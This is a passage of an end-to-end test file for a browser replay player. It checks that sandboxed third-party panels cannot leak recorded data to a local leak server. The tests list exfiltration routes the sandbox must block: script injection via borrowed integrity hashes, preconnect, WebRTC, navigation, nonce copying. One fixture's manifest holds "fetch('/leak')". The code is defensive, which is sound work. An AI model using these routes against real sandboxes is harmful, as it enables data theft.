        await call("click", {
          session: "console-details",
          selector: `#steps li.step[data-step-index="${last}"]`,
        });
        await call("click", {
          session: "console-details",
          selector: '.panel-tab[data-panel-id="console"]',
        });
        expect(await read(rows)).toEqual(["console:warn", "page:error"]);

        await setFilter("WARNING");
        expect(await read(rows)).toEqual(["console:warn"]);
        expect(
          await read(`document.querySelector('.panel-console .panel-status').textContent`),
        ).toBe("1 of 2 messages shown");
        await setFilter("page error");
        expect(await read(rows)).toEqual(["page:error"]);
        await setFilter(SECRET);
        expect(await read(rows)).toEqual([]);
        await setFilter("");
        expect(await read(rows)).toEqual(["console:warn", "page:error"]);

        // The page error: whole message and stack, masked, and a seek to its time.
        const picked = await read(`(() => {
          const row = document.querySelector('.panel-console .prow-console[data-source="page"]');
          const at = row.dataset.t;
          row.click();
          return { at, clock: document.getElementById('clock').dataset.t };
        })()`);
        expect((picked as { at: string; clock: string }).clock).toBe((picked as { at: string }).at);
        const pane = (await read(
          `document.querySelector('.panel-console .panel-detail').textContent`,
        )) as string;
        expect(pane).toContain("Uncaught TypeError: fixture page error");
        expect(pane).toContain("at fixture (");
        expect(pane).toContain(SECRET_ALIAS);
        expect(
          await read(`(() => {
            const all = Array.from(
              document.querySelectorAll('.panel-console .prow-console:not(.prow-head)')
            );
            const current = all.filter(r => r.dataset.current === 'true');
            return {
              pressed: all.filter(r => r.getAttribute('aria-pressed') === 'true').map(r => r.dataset.source),
              currentIsLast: current.length === 1 && current[0] === all[all.length - 1],
            };
          })()`),
        ).toEqual({ pressed: ["page"], currentIsLast: true });

        expect(
          await read(`document.documentElement.outerHTML.includes(${JSON.stringify(SECRET)})`),
        ).toBe(false);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "says the network panel is not captured at the actions tier",
    async () => {
      // The same log with the network events taken out and a manifest that
      // declares the tier which never records them. The panel has to name the
      // tier, since an empty list there is not the same as a quiet page.
      const raw = await readFile(join(workspace, "replay", "events.jsonl"), "utf8");
      const events = raw
        .split("\n")
        .filter(
          (line) => line !== "" && !(JSON.parse(line) as { type: string }).type.startsWith("net/"),
        )
        .join("\n");
      const lean = await writeArtifact({
        workspaceRoot: workspace,
        path: "replay/actions-tier.browx",
        manifest: {
          schemaVersion: 1,
          sessionId: "capture",
          clockOrigin: Date.now(),
          tier: "actions",
          browxaiVersion: "keystone",
          engine: "chromium",
          counts: {},
        },
        events: Buffer.from(`${events}\n`, "utf8"),
      });
      const url = await packPlayer(lean.path, "actions-tier.html");

      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "actions-tier", mode: "attached" });
        await call("navigate", { session: "actions-tier", url });
        await call("wait_for", {
          session: "actions-tier",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });
        const said = await call<{ ok: boolean }>("verify_text", {
          session: "actions-tier",
          selector: ".panel-network .panel-empty-text",
          text: "Not captured at this tier",
        });
        expect(said.ok).toBe(true);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "marks an unknown event type, announces it, and still plays",
    async () => {
      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "unknown", mode: "attached" });
        await call("navigate", { session: "unknown", url: playerUrl });
        await call("wait_for", {
          session: "unknown",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });

        const banner = await call<{ ok: boolean }>("verify_count", {
          session: "unknown",
          selector: '.banner[data-kind="unknown"]',
          n: 1,
        });
        expect(banner.ok).toBe(true);

        const named = await call<{ ok: boolean }>("verify_text", {
          session: "unknown",
          selector: '.banner[data-kind="unknown"]',
          text: FUTURE_TYPE,
        });
        expect(named.ok).toBe(true);

        const marked = await call<{ ok: boolean }>("verify_count", {
          session: "unknown",
          selector: "#strip .mark-unknown",
          n: 1,
        });
        expect(marked.ok).toBe(true);

        // Never blocks playback: the transport is live and the playhead moves.
        const played = await call<{ ok: boolean; value?: unknown }>("eval_js", {
          session: "unknown",
          expr: `(() => {
            const b = document.getElementById('play-pause');
            if (b.disabled) return 'disabled';
            b.click();
            return b.textContent;
          })()`,
        });
        expect(played.value).toBe("Pause");

        const advanced = await call<{ ok: boolean }>("wait_for", {
          session: "unknown",
          selector: '#clock:not([data-t="0"])',
          timeoutMs: 20_000,
        });
        expect(advanced.ok).toBe(true);
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it(
    "says so prominently when the manifest records a truncated capture",
    async () => {
      // Same events, a manifest that says capture was cut short. A silently
      // short replay is worse than a refused one, so this is a separate gate
      // from the happy path rather than an assertion tacked onto it.
      const events = await readFile(join(workspace, "replay", "events.jsonl"));
      const cut = await writeArtifact({
        workspaceRoot: workspace,
        path: "replay/truncated.browx",
        manifest: {
          schemaVersion: 1,
          sessionId: "capture",
          clockOrigin: Date.now(),
          tier: "replay",
          browxaiVersion: "keystone",
          engine: "chromium",
          counts: {},
          truncated: { at: 1234, reason: "size-cap", droppedEvents: 987 },
        },
        events,
      });
      const url = await packPlayer(cut.path, "truncated.html");

      const server = await createServer({ attachCdp: endpoint, headless: true });
      const call = callerFor(server.handlers);
      try {
        await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
        await call("open_session", { session: "truncated", mode: "attached" });
        await call("navigate", { session: "truncated", url });
        await call("wait_for", {
          session: "truncated",
          selector: 'body[data-player-state="ready"]',
          timeoutMs: 30_000,
        });

        const banner = await call<{ ok: boolean }>("verify_visible", {
          session: "truncated",
          selector: '.banner[data-kind="truncated"]',
        });
        expect(banner.ok).toBe(true);

        for (const text of ["incomplete", "size-cap", "987"]) {
          const said = await call<{ ok: boolean }>("verify_text", {
            session: "truncated",
            selector: '.banner[data-kind="truncated"]',
            text,
          });
          expect(said.ok).toBe(true);
        }
      } finally {
        await server.shutdown().catch(() => undefined);
      }
    },
    KEYSTONE_TIMEOUT,
  );
  it.concurrent(
    "runs the element panel in a sandboxed frame over the real log, and a row click seeks the player",
    async () => {
      const { page, done } = await openPlayerPage(playerUrl);
      try {
        await page.click('.panel-tab[data-panel-id="element-targets"]');
        const frameSelector = 'iframe[data-panel-frame="element-targets"]';
        expect(await page.locator(frameSelector).getAttribute("sandbox")).toBe("allow-scripts");
        // The log reaches the frame over the channel, never through its markup.
        expect(await page.locator(frameSelector).getAttribute("srcdoc")).not.toContain(SECRET);

        const rows = page.frameLocator(frameSelector).locator(".target-row");
        await waitFor(async () => (await rows.count()) === 4, {
          timeoutMs: 20_000,
          what: "element panel rows",
        });
        expect(await rows.locator(".target-what").allTextContents()).toEqual([
          '[data-testid="task-input"]',
          '[data-testid="save-btn"]',
          '[data-testid="saved-state"]',
          '[data-testid="saved-state"]',
        ]);

        const at = await rows.nth(1).getAttribute("data-t");
        await rows.nth(1).click();
        await waitFor(
          async () =>
            (await page.evaluate(() => document.getElementById("clock")?.dataset.t)) === at,
          { timeoutMs: 10_000, what: "the player playhead to follow the panel click" },
        );
        // The player told the frame where the playhead went, and the row at it is marked.
        await waitFor(async () => (await rows.nth(1).getAttribute("aria-current")) === "true", {
          timeoutMs: 10_000,
          what: "the playhead marker in the panel",
        });
        expect(await page.frameLocator(frameSelector).locator(".details").textContent()).toContain(
          '[data-testid="save-btn"]',
        );
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "counts what reaches the leak server: requests, connections and datagrams",
    leakCase(async (leak) => {
      // The leak server counts what node itself sends it by HTTP, TCP and UDP.
      // That proves the counters work. It says nothing about what Chromium
      // sends: whether a preconnect or a STUN probe from a browser reaches
      // loopback in CI is recorded by the bare-page case below, not assumed.
      const before = { r: leak.requests, c: leak.connections, d: leak.datagrams };
      await fetch(`${leak.url}/control`);
      expect(leak.requests).toBe(before.r + 1);
      expect(leak.connections).toBeGreaterThan(before.c);
      const udp = createDatagram("udp4");
      await new Promise<void>((resolve) =>
        udp.send("x", leak.udpPort, "127.0.0.1", () => resolve()),
      );
      udp.close();
      await waitFor(() => leak.datagrams > before.d, { what: "the control datagram" });
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "reaches the leak server over HTTP and with an external script from a page with no policy and no hardening",
    leakCase(async (leak) => {
      // The positive control for the hardened cases below: the same probe, in a
      // bare page. What a bare page demonstrably does in CI is asserted: the
      // fetch and an external script reach the server over HTTP. A TCP
      // preconnect and a UDP STUN probe to loopback depend on the browser, and
      // headless Chromium in CI does not always send them, so they are recorded
      // in the output and not asserted. For those two channels a zero in the
      // hardened frame proves nothing here, and the proof is the refusal.
      const url = await writeHarness("probe-harness.html", probeScript(leak));
      const context = await reviewer.newContext();
      try {
        const page = await context.newPage();
        // Not the load event: the probe rewrites the document on a timer, and on
        // a slow box that can come before it.
        await page.goto(url, { waitUntil: "commit" });
        const seen = (): string[] => leak.log.map((e) => e.path ?? e.kind);
        const has = (prefix: string): boolean => seen().some((x) => x.startsWith(prefix));
        await waitFor(() => has("/probe-fetch") && has("/probe-script-create"), {
          timeoutMs: 20_000,
          what: "the fetch and an external script to reach the leak server",
        });
        const channels = {
          fetch: () => has("/probe-fetch"),
          scriptCreate: () => has("/probe-script-create"),
          scriptAttribute: () => has("/probe-script-attribute"),
          scriptAttributeNS: () => has("/probe-script-attributens"),
          scriptNamedItem: () => has("/probe-script-nameditem"),
          scriptWrite: () => has("/probe-script-write"),
          tcpPreconnect: () => leak.log.some((e) => e.kind === "tcp-connection"),
          udpStun: () => leak.log.some((e) => e.kind === "udp-datagram"),
        };
        // A bounded wait for the slower channels, then report each one.
        await waitFor(() => Object.values(channels).every((moved) => moved()), {
          timeoutMs: 6_000,
          what: "every channel",
        }).catch(() => undefined);
        const report = Object.fromEntries(
          Object.entries(channels).map(([k, moved]) => [k, moved()]),
        );
        console.log(`probe control in a bare page, per channel: ${JSON.stringify(report)}`);
        console.log(`probe control leak log:\n${describeLeaks(leak).join("\n")}`);
      } finally {
        await context.close().catch(() => undefined);
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  /** Run the probe panel in the sandboxed frame and check every form of the
   *  attack against the leak server, one form at a time. */
  async function runProbe(
    leak: LeakServer,
    file: string,
    options: { stripTrustedTypes?: boolean },
  ): Promise<void> {
    const url = await packPlayer(
      captured.artifactPath,
      file,
      [panelFrom("probe", probeScript(leak))],
      options,
    );
    const { page, done } = await openPlayerPage(url);
    try {
      await approvePanels(page, 1);
      const outcome = await tallyOf(page, "probe");
      const forms = [
        "scriptCreate",
        "scriptAttribute",
        "scriptAttributeNS",
        "scriptNamedItem",
        "scriptToggle",
        "scriptParseImport",
        "scriptMarkup",
        "scriptWrite",
      ];
      for (const name of ["preconnect", "webrtc", ...forms]) {
        expect(outcome[name], name).toBe("blocked");
      }
      await expectNoLeak(leak);
      // The leak server counted nothing for any form, by name.
      const seen = leak.paths;
      for (const form of [
        "create",
        "attribute",
        "attributens",
        "nameditem",
        "parse",
        "markup",
        "write",
      ]) {
        expect(
          seen.filter((path) => path.startsWith(`/probe-script-${form}`)),
          form,
        ).toEqual([]);
      }
      expect(seen).toEqual([]);
    } finally {
      await done();
    }
  }

  it.concurrent(
    "refuses an external script that borrows its own policy hash as integrity, by every route",
    leakCase(async (leak) => {
      // Without a nonce, a CSP3 hash source can authorize an external script
      // whose integrity matches, and the request leaves before the check fails.
      // The panel sets src and integrity by property, setAttribute,
      // setAttributeNS, a created Attr in the attribute map, toggleAttribute, a
      // parsed copy imported into the document, innerHTML and document.write,
      // with the data in the query string. Trusted Types are on here, which is
      // the primary control in Chromium.
      await runProbe(leak, "probe-panel.html", {});
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "refuses the same attacks with Trusted Types stripped from the policy, on the runtime guards alone",
    leakCase(async (leak) => {
      // The fallback layer, proven on its own. The player copy under test has
      // no Trusted Types directives in its panel policy. The shipped player is
      // never built this way.
      await runProbe(leak, "probe-panel-no-tt.html", { stripTrustedTypes: true });
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "keeps the player's path and fragment out of reach of a panel",
    async () => {
      const url = await packPlayer(captured.artifactPath, "base-url.html", [baseUrlPanel()]);
      const { page, done } = await openPlayerPage(`${url}#idle=skip`);
      try {
        expect(page.url()).toContain("base-url.html#idle=skip");
        await approvePanels(page, 1);
        expect(await tallyOf(page, "base-url")).toEqual({ base: "about:blank", leaked: [] });
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "asks before it runs a panel that is not part of browxai, and sends it nothing until then",
    async () => {
      const extra = await loadPanelDirectory(join(PANELS_DIR, "response-times"));
      const url = await packPlayer(captured.artifactPath, "consent.html", [extra]);

      const declined = await openPlayerPage(url);
      try {
        const dialog = declined.page.locator("dialog.panel-consent[open]");
        await dialog.waitFor({ timeout: 30_000 });
        const text = (await dialog.textContent()) ?? "";
        expect(text).toContain('Run the panel "Responses"?');
        expect(text).toContain("browxai");
        expect(text).toContain("net/response");
        expect(text).toContain("replay or higher");
        expect(text).toContain("no network access");
        expect(text).toContain("The recorded data is passed to it all the same");
        // Cancel has the focus, and nothing exists for the panel yet.
        expect(await declined.page.evaluate(() => document.activeElement?.className)).toBe(
          "panel-consent-cancel",
        );
        expect(
          await declined.page.locator('iframe[data-panel-frame="response-times"]').count(),
        ).toBe(0);
        expect(
          await declined.page.locator('.panel-tab[data-panel-id="response-times"]').count(),
        ).toBe(0);

        await declined.page.click(".panel-consent-cancel");
        await declined.page.waitForSelector(".banner-notice", { timeout: 10_000 });
        expect(await declined.page.locator(".banner-notice").textContent()).toContain(
          'The panel "Responses" was not run.',
        );
        expect(await declined.page.locator("#panel-tabs .panel-tab").count()).toBe(5);
        expect(await declined.page.locator("iframe.panel-sandbox").count()).toBe(1);
      } finally {
        await declined.done();
      }

      const approved = await openPlayerPage(url);
      try {
        await approvePanels(approved.page, 1);
        await approved.page.waitForSelector('.panel-tab[data-panel-id="response-times"]', {
          timeout: 10_000,
        });
        await approved.page.click('.panel-tab[data-panel-id="response-times"]');
        const rows = approved.page
          .frameLocator('iframe[data-panel-frame="response-times"]')
          .locator(".response-row");
        await waitFor(async () => (await rows.count()) === 1, {
          timeoutMs: 20_000,
          what: "response-times rows after approval",
        });
      } finally {
        await approved.done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "holds a panel that builds every network route from strings at run time",
    leakCase(async (leak) => {
      const url = await packPlayer(captured.artifactPath, "channels-panel.html", [
        channelsPanel(leak),
      ]);
      const { page, done } = await openPlayerPage(url);
      try {
        await approvePanels(page, 1);
        const outcome = await tallyOf(page, "channels");
        for (const name of [
          "fetch",
          "xhr",
          "image",
          // No unsafe-eval: string code does not run.
          "eval",
          "function",
          // The runtime takes these away before the panel script runs.
          "beacon",
          "webrtc",
          "webrtcPrefixed",
          "websocket",
          "eventsource",
          "worker",
          "linkElement",
          "iframeElement",
        ]) {
          expect(outcome[name], name).toBe("blocked");
        }
        expect(Object.values(outcome)).not.toContain("LOADED");
        // Nothing arrived over HTTP, TCP or UDP. Only the HTTP counter is shown
        // to move for this probe in a bare page in CI. For TCP and UDP the proof
        // is the outcome above: the constructor and the element were refused.
        await expectNoLeak(leak);
        // The rest of the player is unaffected by the failed panel.
        expect(
          await page.locator('.panel-tab[data-panel-id="network"]').getAttribute("data-empty"),
        ).toBe("false");
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  for (const [id, label] of NAVIGATION_FORMS) {
    it.concurrent(
      `stops a panel that tries to move its frame by ${label}`,
      leakCase(async (leak) => {
        // The panel reports nothing, so the leak server is the only witness. A
        // navigation that was allowed leaves within milliseconds, and a data: or
        // blob: document that loaded would fetch from the server.
        //
        // The two location forms to an http host are a documented limit. The
        // navigation is refused by frame-src, so no request, path or body reaches
        // the host, but the browser opens a TCP connection to the host name
        // first, which CI observed as one connection and no request. Those two
        // assert what holds: no HTTP request and no other kind of event, and at
        // most one connection for the one attempt. They record the connection and
        // do not require it to be absent. Every other form must show nothing.
        const url = await packPlayer(captured.artifactPath, `nav-${id}.html`, [
          navigationPanel(leak, id),
        ]);
        const { page, done } = await openPlayerPage(url);
        try {
          await page.evaluate((text) => {
            window.addEventListener("message", (e) => {
              if (e.data === text) document.documentElement.dataset.navAttempt = "seen";
            });
          }, NAV_ATTEMPT);
          await approvePanels(page, 1);
          await page.waitForSelector(`.panel-tab[data-panel-id="nav-${id}"]`, {
            state: "attached",
            timeout: 20_000,
          });
          // The window below starts once the panel's script got to its attempt.
          await page.waitForSelector("html[data-nav-attempt]", {
            state: "attached",
            timeout: 30_000,
          });
          if (HOST_NAME_LEAK_FORMS.has(id)) {
            await leakWindow(leak, NAV_SETTLE_MS);
            // A second connection for the same attempt would follow the first
            // closely, so let the server go quiet before counting.
            await goneQuiet(leak, 500);
            const events = leak.log;
            expect(
              describeLeaks(leak).filter((_, i) => events[i]?.kind !== "http-connection"),
              "events other than a connection on the leak server (a request, a TCP or UDP event)",
            ).toEqual([]);
            expect(
              events.length,
              `connections for one navigation attempt:\n${describeLeaks(leak).join("\n")}`,
            ).toBeLessThanOrEqual(1);
            console.log(
              `navigation form ${id}: ${events.length} connection(s) to the host, no request (documented limit)`,
            );
          } else {
            await expectNoLeak(leak, NAV_SETTLE_MS);
          }
          // The player page itself did not move.
          expect(page.url()).toBe(url);
          expect(await page.locator("body").getAttribute("data-player-state")).toBe("ready");
        } finally {
          await done();
        }
      }),
      KEYSTONE_TIMEOUT,
    );
  }

  it.concurrent(
    "gives a panel no nonce to copy onto a script it injects, and refuses the script",
    async () => {
      const url = await packPlayer(captured.artifactPath, "inject-panel.html", [injectPanel()]);
      const { page, done } = await openPlayerPage(url);
      try {
        await approvePanels(page, 1);
        const outcome = await tallyOf(page, "inject");
        // With a nonce policy the first of these would be 'present' and the
        // injection would run. Hash sources leave nothing to copy.
        expect(outcome.nonceSeen).toBe("empty");
        expect(outcome.withNonce).toBe("blocked");
        expect(outcome.withoutNonce).toBe("blocked");
        expect(outcome.dataUrl).toBe("blocked");
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "reports what a markup preconnect does, as a documented limit and not a guarantee",
    leakCase(async (leak) => {
      // Not an assertion that the hint is blocked. In Chromium the string sink
      // throws under Trusted Types, so nothing is inserted. An engine that does
      // not enforce them relies on the runtime's own sink guards, and on a link
      // removed after insertion, which a browser that preconnects on insertion
      // beats. The threat model lists this as a limit that the consent step
      // covers. The case keeps the element guard asserted and records the rest.
      const url = await packPlayer(captured.artifactPath, "preconnect-panel.html", [
        preconnectPanel(leak),
      ]);
      const { page, done } = await openPlayerPage(url);
      try {
        await approvePanels(page, 1);
        const outcome = await tallyOf(page, "preconnect");
        expect(outcome.createElement).toBe("blocked");
        expect(["blocked", "inserted"]).toContain(outcome.markup);
        expect(await page.locator("body").getAttribute("data-player-state")).toBe("ready");
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "refuses a blocked element however it is spelled, including inside a template or a shadow root",
    leakCase(async (leak) => {
      const url = await packPlayer(captured.artifactPath, "guards-panel.html", [guardsPanel()]);
      const { page, done } = await openPlayerPage(url);
      try {
        await approvePanels(page, 1);
        const outcome = await tallyOf(page, "guards");
        for (const name of [
          "plain",
          "upper",
          "options",
          "prefixed",
          "link",
          "linkNS",
          "object",
          "embed",
          "base",
          "inTemplate",
          "inShadow",
          "inShadowViaNS",
        ]) {
          expect(outcome[name], name).toBe("blocked");
        }
        // Nothing else is in the way of an ordinary element.
        expect(outcome.div).toBe("created");
        // No frame was made, so no second realm exists to hold an unhardened
        // RTCPeerConnection, and the one in this realm is gone.
        expect(outcome.realms).toBe("0");
        expect(outcome.rtc).toBe("blocked");
        await expectNoLeak(leak);
      } finally {
        await done();
      }
    }),
    KEYSTONE_TIMEOUT,
  );

  it.concurrent(
    "refuses a malformed manifest dropped on the player, and adds a good one as a tab",
    async () => {
      const good = await loadPanelDirectory(join(PANELS_DIR, "response-times"));
      const badPath = join(workspace, "bad-panel.json");
      const goodPath = join(workspace, "response-times.json");
      await writeFile(
        badPath,
        JSON.stringify({ ...good, entry: { script: "fetch('/leak')" } }),
        "utf8",
      );
      await writeFile(goodPath, JSON.stringify(good), "utf8");

      const { page, done } = await openPlayerPage(playerUrl);
      try {
        const tabs = page.locator("#panel-tabs .panel-tab");
        expect(await tabs.count()).toBe(5);

        await page.setInputFiles("#file-picker", badPath);
        await page.waitForSelector(".banner-notice", { timeout: 10_000 });
        const notice = (await page.locator(".banner-notice").textContent()) ?? "";
        expect(notice).toContain("bad-panel.json");
        expect(notice).toContain("entry.script: calls fetch()");
        expect(await tabs.count()).toBe(5);
        // The replay stays open and usable.
        expect(await page.locator("body").getAttribute("data-player-state")).toBe("ready");

        await page.setInputFiles("#file-picker", goodPath);
        // It is not part of browxai, so the player asks before it adds the tab.
        await approvePanels(page, 1);
        await page.waitForSelector('.panel-tab[data-panel-id="response-times"]', {
          timeout: 10_000,
        });
        expect(await tabs.count()).toBe(6);
        expect(await page.locator(".banner-notice").count()).toBe(0);

        await page.click('.panel-tab[data-panel-id="response-times"]');
        const rows = page
          .frameLocator('iframe[data-panel-frame="response-times"]')
          .locator(".response-row");
        await waitFor(async () => (await rows.count()) === 1, {
          timeoutMs: 20_000,
          what: "response-times rows",
        });
      } finally {
        await done();
      }
    },
    KEYSTONE_TIMEOUT,
  );
});
